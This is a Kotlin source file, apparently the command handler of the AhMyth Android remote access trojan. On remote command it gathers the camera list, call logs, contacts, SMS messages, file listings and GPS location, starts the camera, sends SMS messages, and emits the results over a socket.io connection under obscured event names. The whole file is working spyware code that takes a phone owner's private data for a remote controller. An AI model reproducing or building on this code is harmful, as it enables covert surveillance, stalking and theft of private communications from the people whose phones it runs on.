package ahmyth.mine.king.ahmyth

import android.util.Log
import io.socket.client.Socket
import org.json.JSONArray
import org.json.JSONObject

object CommandHandler {

    private const val TAG = "CommandHandler"

    private fun getSocket(): Socket? = ConnectionManager.getSocket()

    fun sendCameraList() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val cameraManager = CameraManager(ConnectionManager.getContextOfApplication()!!)
                val cameraList = cameraManager.findCameraList()
                if (cameraList != null) {
                    val socket = getSocket()
                    socket?.emit("x0000ca", arrayOf(cameraList))
                }
            } catch (e: Exception) {
                Log.e(TAG, "Error sending camera list", e)
            }
        }
    }

    fun startCamera(cameraId: Int) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val cameraManager = CameraManager(ConnectionManager.getContextOfApplication()!!)
                cameraManager.startUp(cameraId)
            } catch (e: Exception) {
                Log.e(TAG, "Error starting camera", e)
            }
        }
    }

    fun sendCallsLogs() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val calls = CallsManager.getCallsLogs()
                val socket = getSocket()
                socket?.emit("x0000cl", arrayOf(calls))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending calls logs", e)
            }
        }
    }

    fun sendContacts() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val contacts = ContactsManager.getContacts()
                val socket = getSocket()
                socket?.emit("x0000cn", arrayOf(contacts))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending contacts", e)
            }
        }
    }

    fun sendSms(phoneNo: String, message: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val sent = SMSManager.sendSMS(phoneNo, message)
                val socket = getSocket()
                socket?.emit("x0000sm", arrayOf(JSONObject().put("sent", sent)))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending SMS", e)
            }
        }
    }

    fun sendSmsList() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val smsList = SMSManager.getSMSList()
                val socket = getSocket()
                socket?.emit("x0000sm", arrayOf(smsList))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending SMS list", e)
            }
        }
    }

    fun sendFileList(path: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val fileList = FileManager.walk(path)
                val socket = getSocket()
                socket?.emit("x0000fm", arrayOf(fileList))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending file list", e)
            }
        }
    }

    fun sendLocation() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val locManager = LocManager(ConnectionManager.getContextOfApplication()!!)
                val location = locManager.getLocation()
                val json = JSONObject()
                if (location != null) {
                    json.put("enable", true)
                    json.put("lat", location.latitude)
                    json.put("lng", location.longitude)
                } else {
                    json.put("enable", false)
                }
                val socket = getSocket()
                socket?.emit("x0000lm", arrayOf(json))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending location", e)
            }
        }
    }
}